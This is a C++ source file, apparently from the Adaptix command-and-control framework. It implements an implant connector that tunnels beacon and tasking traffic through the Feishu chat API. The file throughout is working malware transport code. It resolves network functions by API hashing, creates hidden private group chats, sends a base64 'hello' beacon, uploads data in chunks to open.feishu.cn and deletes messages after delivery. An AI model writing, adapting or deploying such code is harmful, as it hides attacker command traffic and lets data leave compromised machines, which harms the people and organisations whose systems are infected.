#include "ConnectorFeishuChat.h"
#include "Agent.h"
#include "ApiLoader.h"
#include "ApiDefines.h"
#include "ProcLoader.h"
#include "TransportUtils.h"
#include "Crypt.h"
#include "utils.h"

#ifndef TRUE
#define TRUE 1
#endif
#ifndef FALSE
#define FALSE 0
#endif
#ifndef FILE_APPEND_DATA
#define FILE_APPEND_DATA 0x00000004
#define FILE_SHARE_READ 0x00000001
#define FILE_SHARE_WRITE 0x00000002
#define OPEN_ALWAYS 4
#define FILE_ATTRIBUTE_NORMAL 0x00000080
#endif
#ifndef GENERIC_READ
#define GENERIC_READ 0x80000000
#define GENERIC_WRITE 0x40000000
#define OPEN_EXISTING 3
#define CREATE_ALWAYS 2
#endif

#define FCHAT_LOG_FILE "feishu_chat_debug.log"

void FeishuChatLogWrite(const char* level, const char* fmt, ...)
{
    HANDLE h=ApiWin->CreateFileA(FCHAT_LOG_FILE,FILE_APPEND_DATA,FILE_SHARE_READ|FILE_SHARE_WRITE,NULL,OPEN_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL);
    if(h==INVALID_HANDLE_VALUE)return;
    SYSTEMTIME st;ApiWin->GetLocalTime(&st);CHAR b[4096];int n=ApiWin->snprintf(b,sizeof(b),"[%04d-%02d-%02d %02d:%02d:%02d] [FeishuChat] [%s] ",st.wYear,st.wMonth,st.wDay,st.wHour,st.wMinute,st.wSecond,level);
    va_list a;va_start(a,fmt);n+=ApiWin->vsnprintf(b+n,sizeof(b)-n,fmt,a);va_end(a);if(n<(int)sizeof(b)-2){b[n++]='\r';b[n++]='\n';}DWORD w=0;ApiWin->WriteFile(h,b,n,&w,NULL);ApiNt->NtClose(h);
}

static CHAR* Find(const CHAR* h,const CHAR* n){if(!h||!n)return NULL;ULONG nl=StrLenA(n);if(!nl)return(CHAR*)h;for(const CHAR*p=h;*p;p++){ULONG i=0;while(i<nl&&p[i]&&p[i]==n[i])i++;if(i==nl)return(CHAR*)p;}return NULL;}
static CHAR* Dup(FEISHUCHATFUNC*f,const CHAR*s){if(!s)return NULL;ULONG n=StrLenA(s);CHAR*r=(CHAR*)f->LocalAlloc(LPTR,n+1);if(r)memcpy(r,s,n);return r;}
static BOOL Eq(const CHAR*a,const CHAR*b){if(!a||!b)return FALSE;ULONG na=StrLenA(a),nb=StrLenA(b);return na==nb&&memcmp(a,b,na)==0;}
static long JsonInt(const CHAR*j,const CHAR*k,long d){if(!j||!k)return d;CHAR pat[128];ApiWin->snprintf(pat,sizeof(pat),"\"%s\"",k);CHAR*p=Find(j,pat);if(!p)return d;p+=StrLenA(pat);while(*p&&*p!=':')p++;if(!*p)return d;p++;while(*p==' '||*p=='\t'||*p=='\r'||*p=='\n')p++;BOOL neg=FALSE;if(*p=='-'){neg=TRUE;p++;}long v=0;BOOL any=FALSE;while(*p>='0'&&*p<='9'){any=TRUE;v=v*10+(*p-'0');p++;}return any?(neg?-v:v):d;}
static BOOL JsonBool(const CHAR*j,const CHAR*k,BOOL d){if(!j||!k)return d;CHAR pat[128];ApiWin->snprintf(pat,sizeof(pat),"\"%s\"",k);CHAR*p=Find(j,pat);if(!p)return d;p=StrChrA(p,':');if(!p)return d;p++;while(*p==' '||*p=='\t')p++;if(!memcmp(p,"true",4))return TRUE;if(!memcmp(p,"false",5))return FALSE;return d;}
static BOOL JsonUnescapeInPlace(CHAR*s){if(!s)return FALSE;CHAR*r=s,*w=s;while(*r){if(*r!='\\'){*w++=*r++;continue;}r++;if(!*r)return FALSE;switch(*r){case '\"':*w++='\"';break;case '\\':*w++='\\';break;case '/':*w++='/';break;case 'b':*w++='\b';break;case 'f':*w++='\f';break;case 'n':*w++='\n';break;case 'r':*w++='\r';break;case 't':*w++='\t';break;default:return FALSE;}r++;}*w=0;return TRUE;}
static BOOL JsonContainingObject(CHAR*json,CHAR*pos,CHAR**outStart,CHAR**outEnd){if(!json||!pos||pos<json||!outStart||!outEnd)return FALSE;CHAR*stack[32];int depth=0;BOOL inString=FALSE,escaped=FALSE;for(CHAR*q=json;*q&&q<=pos;q++){if(inString){if(escaped)escaped=FALSE;else if(*q=='\\')escaped=TRUE;else if(*q=='\"')inString=FALSE;continue;}if(*q=='\"')inString=TRUE;else if(*q=='{'){if(depth>=32)return FALSE;stack[depth++]=q;}else if(*q=='}'){if(depth<=0)return FALSE;depth--;}}if(depth<=0)return FALSE;CHAR*start=stack[depth-1];int level=0;inString=FALSE;escaped=FALSE;for(CHAR*q=start;*q;q++){if(inString){if(escaped)escaped=FALSE;else if(*q=='\\')escaped=TRUE;else if(*q=='\"')inString=FALSE;continue;}if(*q=='\"')inString=TRUE;else if(*q=='{')level++;else if(*q=='}'&&--level==0){*outStart=start;*outEnd=q+1;return TRUE;}}return FALSE;}
static void UrlEncode(const CHAR*s,CHAR*d,ULONG cap){const CHAR*h="0123456789ABCDEF";ULONG n=0;for(;s&&*s&&n+4<cap;s++){BYTE c=(BYTE)*s;if((c>='a'&&c<='z')||(c>='A'&&c<='Z')||(c>='0'&&c<='9')||c=='-'||c=='_'||c=='.'||c=='~')d[n++]=c;else{d[n++]='%';d[n++]=h[c>>4];d[n++]=h[c&15];}}d[n]=0;}

// Compact SHA-256 used only for envelope integrity; task/result RC4 stays exclusively in Exchange.
typedef struct{DWORD h[8];BYTE b[64];ULONGLONG bits;ULONG n;}SH;
static DWORD RR(DWORD x,DWORD n){return(x>>n)|(x<<(32-n));}
static void SHBlock(SH*s,const BYTE*b){static const DWORD k[64]={0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2};DWORD w[64];for(int i=0;i<16;i++)w[i]=((DWORD)b[i*4]<<24)|((DWORD)b[i*4+1]<<16)|((DWORD)b[i*4+2]<<8)|b[i*4+3];for(int i=16;i<64;i++){DWORD a=RR(w[i-15],7)^RR(w[i-15],18)^(w[i-15]>>3),z=RR(w[i-2],17)^RR(w[i-2],19)^(w[i-2]>>10);w[i]=w[i-16]+a+w[i-7]+z;}DWORD a=s->h[0],c=s->h[1],d=s->h[2],e=s->h[3],f=s->h[4],g=s->h[5],h=s->h[6],q=s->h[7];for(int i=0;i<64;i++){DWORD s1=RR(f,6)^RR(f,11)^RR(f,25),ch=(f&g)^((~f)&h),t1=q+s1+ch+k[i]+w[i],s0=RR(a,2)^RR(a,13)^RR(a,22),maj=(a&c)^(a&d)^(c&d),t2=s0+maj;q=h;h=g;g=f;f=e+t1;e=d;d=c;c=a;a=t1+t2;}s->h[0]+=a;s->h[1]+=c;s->h[2]+=d;s->h[3]+=e;s->h[4]+=f;s->h[5]+=g;s->h[6]+=h;s->h[7]+=q;}
static void SHInit(SH*s){DWORD h[8]={0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};memcpy(s->h,h,sizeof(h));s->bits=0;s->n=0;}
static void SHPut(SH*s,const BYTE*p,ULONG n){s->bits+=(ULONGLONG)n*8;while(n){ULONG z=64-s->n;if(z>n)z=n;memcpy(s->b+s->n,p,z);s->n+=z;p+=z;n-=z;if(s->n==64){SHBlock(s,s->b);s->n=0;}}}
static void SHDone(SH*s,BYTE out[32]){ULONGLONG bits=s->bits;BYTE one=0x80;SHPut(s,&one,1);BYTE z=0;while(s->n!=56)SHPut(s,&z,1);BYTE q[8];for(int i=0;i<8;i++)q[7-i]=(BYTE)(bits>>(i*8));SHPut(s,q,8);for(int i=0;i<8;i++){out[i*4]=(BYTE)(s->h[i]>>24);out[i*4+1]=(BYTE)(s->h[i]>>16);out[i*4+2]=(BYTE)(s->h[i]>>8);out[i*4+3]=(BYTE)s->h[i];}}
static void SHAHex(const BYTE*p,ULONG n,CHAR out[65]){SH s;BYTE d[32];const CHAR*h="0123456789abcdef";SHInit(&s);if(p&&n)SHPut(&s,p,n);SHDone(&s,d);for(int i=0;i<32;i++){out[i*2]=h[d[i]>>4];out[i*2+1]=h[d[i]&15];}out[64]=0;}

static BOOL Append(CHAR*b,ULONG cap,ULONG*o,const CHAR*s){ULONG n=StrLenA(s);if(*o+n>=cap)return FALSE;memcpy(b+*o,s,n);*o+=n;b[*o]=0;return TRUE;}
static CHAR* BuildContent(FEISHUCHATFUNC*f,const CHAR*env){ULONG cap=StrLenA(env)*2+64;CHAR*out=(CHAR*)f->LocalAlloc(LPTR,cap);if(!out)return NULL;ULONG n=0;Append(out,cap,&n,"{\"text\":\"");if(!TransportJsonAppendEscaped(out,cap,&n,env)){f->LocalFree(out);return NULL;}Append(out,cap,&n,"\"}");return out;}
static void NewID(CHAR out[25]){ApiWin->snprintf(out,25,"%08x%08x%08x",GenerateRandom32(),GenerateRandom32(),GenerateRandom32());}
static void UUIDFor(const CHAR*msg,ULONG seq,CHAR out[48]){DWORD h=2166136261;for(const CHAR*p=msg;*p;p++)h=(h^(BYTE)*p)*16777619;h=(h^seq)*16777619;ApiWin->snprintf(out,48,"fc-%08x-%08x-%08x",h,seq,(DWORD)StrLenA(msg));}

ConnectorFeishuChat::ConnectorFeishuChat()
{
    func=(FEISHUCHATFUNC*)ApiWin->LocalAlloc(LPTR,sizeof(FEISHUCHATFUNC));if(!func)return;memset(func,0,sizeof(*func));
    func->LocalAlloc=ApiWin->LocalAlloc;func->LocalReAlloc=ApiWin->LocalReAlloc;func->LocalFree=ApiWin->LocalFree;func->LoadLibraryA=ApiWin->LoadLibraryA;func->GetProcAddress=ApiWin->GetProcAddress;func->GetLastError=ApiWin->GetLastError;
    HMODULE k=func->LoadLibraryA("kernel32.dll");if(k)func->ReadFile=(FEISHU_READ_FILE)func->GetProcAddress(k,"ReadFile");
    HMODULE m=func->LoadLibraryA("wininet.dll");if(m){func->InternetOpenA=(decltype(InternetOpenA)*)GetSymbolAddress(m,HASH_FUNC_INTERNETOPENA);func->InternetConnectA=(decltype(InternetConnectA)*)GetSymbolAddress(m,HASH_FUNC_INTERNETCONNECTA);func->HttpOpenRequestA=(decltype(HttpOpenRequestA)*)GetSymbolAddress(m,HASH_FUNC_HTTPOPENREQUESTA);func->HttpSendRequestA=(decltype(HttpSendRequestA)*)GetSymbolAddress(m,HASH_FUNC_HTTPSENDREQUESTA);func->HttpQueryInfoA=(decltype(HttpQueryInfoA)*)GetSymbolAddress(m,HASH_FUNC_HTTPQUERYINFOA);func->InternetReadFile=(decltype(InternetReadFile)*)GetSymbolAddress(m,HASH_FUNC_INTERNETREADFILE);func->InternetCloseHandle=(decltype(InternetCloseHandle)*)GetSymbolAddress(m,HASH_FUNC_INTERNETCLOSEHANDLE);}
    recent_physical_ids=(CHAR**)func->LocalAlloc(LPTR,4096*sizeof(CHAR*));recent_logical_ids=(CHAR**)func->LocalAlloc(LPTR,4096*sizeof(CHAR*));FCHAT_INFO("default constructor");
}

ConnectorFeishuChat::~ConnectorFeishuChat(){CloseConnector();if(app_id)func->LocalFree(app_id);if(app_secret)func->LocalFree(app_secret);if(agent_id_hex)func->LocalFree(agent_id_hex);if(beat_data)func->LocalFree(beat_data);if(recent_physical_ids){for(ULONG i=0;i<recent_physical_count;i++)if(recent_physical_ids[i])func->LocalFree(recent_physical_ids[i]);func->LocalFree(recent_physical_ids);}if(recent_logical_ids){for(ULONG i=0;i<recent_logical_count;i++)if(recent_logical_ids[i])func->LocalFree(recent_logical_ids[i]);func->LocalFree(recent_logical_ids);}if(func)func->LocalFree(func);}

BOOL ConnectorFeishuChat::SetProfile(void* profile,BYTE* beat,ULONG beatSize)
{
    typedef struct{ULONG size;BYTE*data;}ProfileGenericFeishuChat;ProfileGenericFeishuChat*p=(ProfileGenericFeishuChat*)profile;if(!p||!p->data||!func)return FALSE;
    CHAR*j=(CHAR*)p->data;app_id=TransportJsonExtractString(j,"app_id",func->LocalAlloc);app_secret=TransportJsonExtractString(j,"app_secret",func->LocalAlloc);if(!app_id||!app_secret||!StrLenA(app_id)||!StrLenA(app_secret)){FCHAT_ERROR("SetProfile missing root credential fields");return FALSE;}
    poll_interval=(ULONG)JsonInt(j,"poll_interval_sec",5);if(poll_interval<3||poll_interval>60)poll_interval=5;recv_timeout=(ULONG)JsonInt(j,"recv_timeout_sec",600);if(recv_timeout<600||recv_timeout>3600)recv_timeout=600;
    if(!this->agent||!this->agent->info){FCHAT_ERROR("SetProfile agent not installed by framework");return FALSE;}agent_id_hex=(CHAR*)func->LocalAlloc(LPTR,9);ApiWin->snprintf(agent_id_hex,9,"%08x",this->agent->info->agent_id);
    beat_data=(BYTE*)func->LocalAlloc(LPTR,beatSize);if(!beat_data)return FALSE;memcpy(beat_data,beat,beatSize);beat_data_size=beatSize;LoadCheckpoint();FCHAT_INFO("SetProfile agent=%s beat=%d",agent_id_hex,beatSize);return TRUE;
}

BOOL ConnectorFeishuChat::HttpJson(const CHAR*method,const CHAR*path,const CHAR*body,BYTE**response,ULONG*responseSize,DWORD*status,BOOL retryAuth)
{
    *response=NULL;*responseSize=0;if(status)*status=0;if(!func||!func->InternetOpenA||!func->InternetReadFile)return FALSE;
    HINTERNET hi=func->InternetOpenA("Adaptix-FeishuChat/1",INTERNET_OPEN_TYPE_PRECONFIG,NULL,NULL,0);if(!hi)return FALSE;HINTERNET hc=func->InternetConnectA(hi,"open.feishu.cn",443,NULL,NULL,INTERNET_SERVICE_HTTP,0,0);if(!hc){func->InternetCloseHandle(hi);return FALSE;}
    CHAR acc[]={'*','/','*',0};LPCSTR accepts[]={acc,0};HINTERNET hr=func->HttpOpenRequestA(hc,method,path,NULL,NULL,accepts,INTERNET_FLAG_SECURE|INTERNET_FLAG_RELOAD|INTERNET_FLAG_NO_CACHE_WRITE|INTERNET_FLAG_NO_COOKIES,0);if(!hr){func->InternetCloseHandle(hc);func->InternetCloseHandle(hi);return FALSE;}
    CHAR headers[8192];ULONG hn=0;headers[0]=0;if(body)Append(headers,sizeof(headers),&hn,"Content-Type: application/json; charset=utf-8\r\n");if(access_token){Append(headers,sizeof(headers),&hn,"Authorization: Bearer ");Append(headers,sizeof(headers),&hn,access_token);Append(headers,sizeof(headers),&hn,"\r\n");}
    BOOL ok=func->HttpSendRequestA(hr,headers,hn,(LPVOID)body,body?StrLenA(body):0);DWORD sc=0,sl=sizeof(sc),idx=0;if(ok)func->HttpQueryInfoA(hr,HTTP_QUERY_STATUS_CODE|HTTP_QUERY_FLAG_NUMBER,&sc,&sl,&idx);if(status)*status=sc;
    ULONG cap=8192,n=0;BYTE*b=(BYTE*)func->LocalAlloc(LPTR,cap);if(!b)ok=FALSE;while(ok){BYTE tmp[4096];DWORD got=0;if(!func->InternetReadFile(hr,tmp,sizeof(tmp),&got)){ok=FALSE;break;}if(!got)break;if(n+got+1>cap){ULONG nc=cap*2;while(nc<n+got+1)nc*=2;if(nc>4*1024*1024){ok=FALSE;break;}BYTE*nb=(BYTE*)func->LocalAlloc(LPTR,nc);if(!nb){ok=FALSE;break;}if(n)memcpy(nb,b,n);func->LocalFree(b);b=nb;cap=nc;}memcpy(b+n,tmp,got);n+=got;}if(b)b[n]=0;func->InternetCloseHandle(hr);func->InternetCloseHandle(hc);func->InternetCloseHandle(hi);
    if(!ok){if(b)func->LocalFree(b);return FALSE;}long code=JsonInt((CHAR*)b,"code",sc>=200&&sc<300?0:-1);if((sc==401||code==234002)&&retryAuth){func->LocalFree(b);if(RefreshAccessToken(TRUE))return HttpJson(method,path,body,response,responseSize,status,FALSE);return FALSE;}if((sc!=0&&(sc<200||sc>=300))||code!=0){FCHAT_WARN("HTTP %s status=%d code=%d",method,sc,code);func->LocalFree(b);return FALSE;}*response=b;*responseSize=n;return TRUE;
}

BOOL ConnectorFeishuChat::RefreshAccessToken(BOOL force)
{
    if(!force&&access_token&&(DWORD)(token_expiry_ms-GetTickCount())>30UL*60*1000)return TRUE;ULONG cap=StrLenA(app_id)+StrLenA(app_secret)+128;CHAR*body=(CHAR*)func->LocalAlloc(LPTR,cap);ULONG n=0;Append(body,cap,&n,"{\"app_id\":\"");TransportJsonAppendEscaped(body,cap,&n,app_id);Append(body,cap,&n,"\",\"app_secret\":\"");TransportJsonAppendEscaped(body,cap,&n,app_secret);Append(body,cap,&n,"\"}");BYTE*r=NULL;ULONG rs=0;DWORD st=0;CHAR*old=access_token;access_token=NULL;BOOL ok=HttpJson("POST","/open-apis/auth/v3/tenant_access_token/internal",body,&r,&rs,&st,FALSE);func->LocalFree(body);access_token=old;if(!ok)return FALSE;CHAR*tok=TransportJsonExtractString((CHAR*)r,"tenant_access_token",func->LocalAlloc);long ex=JsonInt((CHAR*)r,"expire",0);func->LocalFree(r);if(!tok||ex<=0){if(tok)func->LocalFree(tok);return FALSE;}if(access_token)func->LocalFree(access_token);access_token=tok;token_expiry_ms=(DWORD)(GetTickCount()+(DWORD)ex*1000);FCHAT_INFO("token refreshed expire=%d",ex);return TRUE;
}

BOOL ConnectorFeishuChat::ValidateChat(const CHAR*id,const CHAR*expectedMarker,CHAR**outTenant)
{
    CHAR enc[512],path[1024];UrlEncode(id,enc,sizeof(enc));ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats/%s?user_id_type=open_id",enc);BYTE*r=NULL;ULONG rs=0;DWORD st=0;if(!HttpJson("GET",path,NULL,&r,&rs,&st,TRUE))return FALSE;
    CHAR*name=TransportJsonExtractString((CHAR*)r,"name",func->LocalAlloc),*desc=TransportJsonExtractString((CHAR*)r,"description",func->LocalAlloc),*mode=TransportJsonExtractString((CHAR*)r,"chat_mode",func->LocalAlloc),*type=TransportJsonExtractString((CHAR*)r,"chat_type",func->LocalAlloc),*gmt=TransportJsonExtractString((CHAR*)r,"group_message_type",func->LocalAlloc),*stat=TransportJsonExtractString((CHAR*)r,"chat_status",func->LocalAlloc),*tenant=TransportJsonExtractString((CHAR*)r,"tenant_key",func->LocalAlloc);
    BOOL ok=Eq(name,expectedMarker)&&Eq(desc,expectedMarker)&&Eq(mode,"group")&&Eq(type,"private")&&Eq(gmt,"chat")&&Eq(stat,"normal")&&tenant&&StrLenA(tenant)&&(tenant_key==NULL||Eq(tenant_key,tenant));if(ok&&outTenant)*outTenant=Dup(func,tenant);
    if(name)func->LocalFree(name);if(desc)func->LocalFree(desc);if(mode)func->LocalFree(mode);if(type)func->LocalFree(type);if(gmt)func->LocalFree(gmt);if(stat)func->LocalFree(stat);if(tenant)func->LocalFree(tenant);func->LocalFree(r);return ok;
}

BOOL ConnectorFeishuChat::CreateChat(const CHAR*marker,ULONG gen,CHAR**outChatID,CHAR**outTenant)
{
    CHAR uuid[48],path[512];DWORD h=2166136261;for(const CHAR*p=marker;*p;p++)h=(h^(BYTE)*p)*16777619;ApiWin->snprintf(uuid,sizeof(uuid),"fc-chat-%08x-%06d",h,gen);ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats?uuid=%s&user_id_type=open_id",uuid);
    CHAR body[1024];ULONG n=0;Append(body,sizeof(body),&n,"{\"name\":\"");TransportJsonAppendEscaped(body,sizeof(body),&n,marker);Append(body,sizeof(body),&n,"\",\"description\":\"");TransportJsonAppendEscaped(body,sizeof(body),&n,marker);Append(body,sizeof(body),&n,"\",\"chat_mode\":\"group\",\"chat_type\":\"private\",\"group_message_type\":\"chat\",\"join_message_visibility\":\"not_anyone\",\"leave_message_visibility\":\"not_anyone\",\"membership_approval\":\"no_approval_required\"}");
    BYTE*r=NULL;ULONG rs=0;DWORD st=0;if(!HttpJson("POST",path,body,&r,&rs,&st,TRUE))return FALSE;*outChatID=TransportJsonExtractString((CHAR*)r,"chat_id",func->LocalAlloc);*outTenant=TransportJsonExtractString((CHAR*)r,"tenant_key",func->LocalAlloc);func->LocalFree(r);return*outChatID!=NULL;
}

BOOL ConnectorFeishuChat::ResolveOrCreateChat()
{
    CHAR wanted[96];ApiWin->snprintf(wanted,sizeof(wanted),"feishu-chat-v1|a=%s|g=%06d",agent_id_hex,generation);CHAR*cursor=chat_page_token?Dup(func,chat_page_token):NULL;CHAR*winner=NULL,*winnerTenant=NULL;BOOL ended=FALSE;
    for(ULONG page=0;page<5&&!ended;page++){CHAR path[2048];if(cursor){CHAR enc[1024];UrlEncode(cursor,enc,sizeof(enc));ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats?sort_type=ByCreateTimeAsc&page_token=%s",enc);}else ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats?sort_type=ByCreateTimeAsc");BYTE*r=NULL;ULONG rs=0;DWORD st=0;if(!HttpJson("GET",path,NULL,&r,&rs,&st,TRUE)){if(cursor)func->LocalFree(cursor);return FALSE;}CHAR*p=(CHAR*)r;while((p=Find(p,"\"chat_id\""))!=NULL){CHAR*next=Find(p+9,"\"chat_id\"");CHAR*id=TransportJsonExtractStringInRange(p,next,"chat_id",func->LocalAlloc);CHAR*name=TransportJsonExtractStringInRange(p,next,"name",func->LocalAlloc);if(id&&name&&Eq(name,wanted)){CHAR*ten=NULL;if(ValidateChat(id,wanted,&ten)&&(!winner||memcmp(id,winner,StrLenA(id)<StrLenA(winner)?StrLenA(id):StrLenA(winner))<0)){if(winner)func->LocalFree(winner);if(winnerTenant)func->LocalFree(winnerTenant);winner=Dup(func,id);winnerTenant=ten;ten=NULL;}if(ten)func->LocalFree(ten);}if(id)func->LocalFree(id);if(name)func->LocalFree(name);if(!next)break;p=next;}
        BOOL more=JsonBool((CHAR*)r,"has_more",FALSE);CHAR*nextTok=TransportJsonExtractString((CHAR*)r,"page_token",func->LocalAlloc);func->LocalFree(r);if(cursor)func->LocalFree(cursor);cursor=NULL;if(!more){ended=TRUE;if(chat_page_token){func->LocalFree(chat_page_token);chat_page_token=NULL;}}else if(!nextTok||!StrLenA(nextTok)||(chat_page_token&&Eq(chat_page_token,nextTok))){if(nextTok)func->LocalFree(nextTok);break;}else{cursor=nextTok;if(chat_page_token)func->LocalFree(chat_page_token);chat_page_token=Dup(func,cursor);}}
    if(cursor)func->LocalFree(cursor);if(!winner){CHAR*id=NULL,*ten=NULL;if(!CreateChat(wanted,generation,&id,&ten))return FALSE;if(!ValidateChat(id,wanted,&winnerTenant)){if(id)func->LocalFree(id);if(ten)func->LocalFree(ten);return FALSE;}winner=id;if(ten)func->LocalFree(ten);}if(chat_id)func->LocalFree(chat_id);chat_id=winner;if(tenant_key)func->LocalFree(tenant_key);tenant_key=winnerTenant;SaveCheckpoint();FCHAT_INFO("resolved chat=%s agent=%s",chat_id,agent_id_hex);return TRUE;
}

static CHAR* MakeEnvelope(FEISHUCHATFUNC*f,const CHAR*agent,const CHAR*direction,const CHAR*creator,const CHAR*kind,const CHAR*msg,ULONG seq,ULONG total,ULONG encodedSize,const CHAR*sha,const CHAR*data,const CHAR*ack)
{
    ULONG cap=(data?StrLenA(data):0)+2048;CHAR*e=(CHAR*)f->LocalAlloc(LPTR,cap);if(!e)return NULL;ULONG n=0;CHAR tmp[512];ApiWin->snprintf(tmp,sizeof(tmp),"{\"v\":1,\"protocol\":\"feishu_chat\",\"agent_id\":\"%s\",\"direction\":\"%s\",\"created_by\":\"%s\",\"kind\":\"%s\",\"msg_id\":\"%s\",\"ack_for\":",agent,direction,creator,kind,msg);Append(e,cap,&n,tmp);if(ack){Append(e,cap,&n,"\"");TransportJsonAppendEscaped(e,cap,&n,ack);Append(e,cap,&n,"\"");}else Append(e,cap,&n,"null");ApiWin->snprintf(tmp,sizeof(tmp),",\"chunk_index\":%u,\"chunk_total\":%u,\"encoded_size\":%u,\"sha256\":\"%s\",\"transfer_id\":null,\"file_name\":null,\"file_size\":null,\"content_type\":null,\"data\":\"",seq,total,encodedSize,sha?sha:"");Append(e,cap,&n,tmp);if(data)TransportJsonAppendEscaped(e,cap,&n,data);Append(e,cap,&n,"\"}");return e;
}

BOOL ConnectorFeishuChat::DoHandshake()
{
    CHAR*enc=TransportBase64Encode(beat_data,beat_data_size,func->LocalAlloc);if(!enc)return FALSE;CHAR sha[65];SHAHex(beat_data,beat_data_size,sha);CHAR msg[25],uuid[48];NewID(msg);UUIDFor(msg,0,uuid);CHAR*env=MakeEnvelope(func,agent_id_hex,"agent_to_listener","agent","hello",msg,0,1,beat_data_size,sha,enc,NULL);func->LocalFree(enc);CHAR*content=BuildContent(func,env);func->LocalFree(env);if(!content)return FALSE;
    ULONG cap=StrLenA(content)+StrLenA(chat_id)+256;CHAR*body=(CHAR*)func->LocalAlloc(LPTR,cap);ULONG n=0;Append(body,cap,&n,"{\"receive_id\":\"");TransportJsonAppendEscaped(body,cap,&n,chat_id);Append(body,cap,&n,"\",\"msg_type\":\"text\",\"content\":\"");TransportJsonAppendEscaped(body,cap,&n,content);Append(body,cap,&n,"\",\"uuid\":\"");Append(body,cap,&n,uuid);Append(body,cap,&n,"\"}");func->LocalFree(content);BYTE*r=NULL;ULONG rs=0;DWORD st=0;BOOL ok=HttpJson("POST","/open-apis/im/v1/messages?receive_id_type=chat_id",body,&r,&rs,&st,TRUE);func->LocalFree(body);if(!ok){FCHAT_WARN("hello create HTTP failed status=%d",st);return FALSE;}CHAR*id=TransportJsonExtractString((CHAR*)r,"message_id",func->LocalAlloc);if(!id)FCHAT_WARN("hello response missing message_id size=%d",rs);func->LocalFree(r);if(!id)return FALSE;if(hello_message_id)func->LocalFree(hello_message_id);hello_message_id=id;FCHAT_INFO("hello created id=%s",id);return WaitForServerHello();
}

BOOL ConnectorFeishuChat::WaitForServerHello()
{
    DWORD started=GetTickCount();while((DWORD)(GetTickCount()-started)<15UL*60*1000){CHAR enc[512],path[1024];UrlEncode(hello_message_id,enc,sizeof(enc));ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages/%s?user_id_type=open_id",enc);BYTE*r=NULL;ULONG rs=0;DWORD st=0;if(HttpJson("GET",path,NULL,&r,&rs,&st,TRUE)){CHAR*th=TransportJsonExtractString((CHAR*)r,"thread_id",func->LocalAlloc);func->LocalFree(r);if(th&&StrLenA(th)){if(thread_id)func->LocalFree(thread_id);thread_id=th;if(PollTasks()&&connected)return TRUE;}else if(th)func->LocalFree(th);}::Sleep(2000);}return FALSE;
}

BOOL ConnectorFeishuChat::SendUplink(const BYTE*data,ULONG size,const CHAR*kind)
{
    ULONG total=size?(size+FEISHU_CHAT_RAW_CHUNK-1)/FEISHU_CHAT_RAW_CHUNK:1;if(total>FEISHU_CHAT_MAX_CHUNKS)return FALSE;CHAR msg[25],sha[65];NewID(msg);SHAHex(data,size,sha);
    for(ULONG i=0;i<total;i++){ULONG lo=i*FEISHU_CHAT_RAW_CHUNK,n=size?((size-lo)>FEISHU_CHAT_RAW_CHUNK?FEISHU_CHAT_RAW_CHUNK:size-lo):0;CHAR*enc=TransportBase64Encode(data?data+lo:NULL,n,func->LocalAlloc);if(!enc&&n)return FALSE;if(!enc)enc=Dup(func,"");CHAR*env=MakeEnvelope(func,agent_id_hex,"agent_to_listener","agent",kind,msg,i,total,size,sha,enc,NULL);func->LocalFree(enc);CHAR*content=BuildContent(func,env);func->LocalFree(env);CHAR uuid[48];UUIDFor(msg,i,uuid);ULONG cap=StrLenA(content)+StrLenA(chat_id)+256;CHAR*body=(CHAR*)func->LocalAlloc(LPTR,cap);ULONG o=0;Append(body,cap,&o,"{\"receive_id\":\"");TransportJsonAppendEscaped(body,cap,&o,chat_id);Append(body,cap,&o,"\",\"msg_type\":\"text\",\"content\":\"");TransportJsonAppendEscaped(body,cap,&o,content);Append(body,cap,&o,"\",\"uuid\":\"");Append(body,cap,&o,uuid);Append(body,cap,&o,"\"}");func->LocalFree(content);BYTE*r=NULL;ULONG rs=0;DWORD st=0;BOOL ok=HttpJson("POST","/open-apis/im/v1/messages?receive_id_type=chat_id",body,&r,&rs,&st,TRUE);func->LocalFree(body);if(r)func->LocalFree(r);if(!ok)return FALSE;if(i+1<total)::Sleep(250);}return TRUE;
}

BOOL ConnectorFeishuChat::DeleteMessage(const CHAR*id,BOOL knownDelivered){CHAR enc[512],path[1024];UrlEncode(id,enc,sizeof(enc));ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages/%s",enc);BYTE*r=NULL;ULONG rs=0;DWORD st=0;BOOL ok=HttpJson("DELETE",path,NULL,&r,&rs,&st,TRUE);if(r)func->LocalFree(r);if(!ok&&knownDelivered)FCHAT_WARN("delete pending id=%s",id);return ok;}

BOOL ConnectorFeishuChat::SeenPhysical(const CHAR*id){for(ULONG i=0;i<recent_physical_count;i++)if(Eq(recent_physical_ids[i],id))return TRUE;return FALSE;}BOOL ConnectorFeishuChat::SeenLogical(const CHAR*id){for(ULONG i=0;i<recent_logical_count;i++)if(Eq(recent_logical_ids[i],id))return TRUE;return FALSE;}
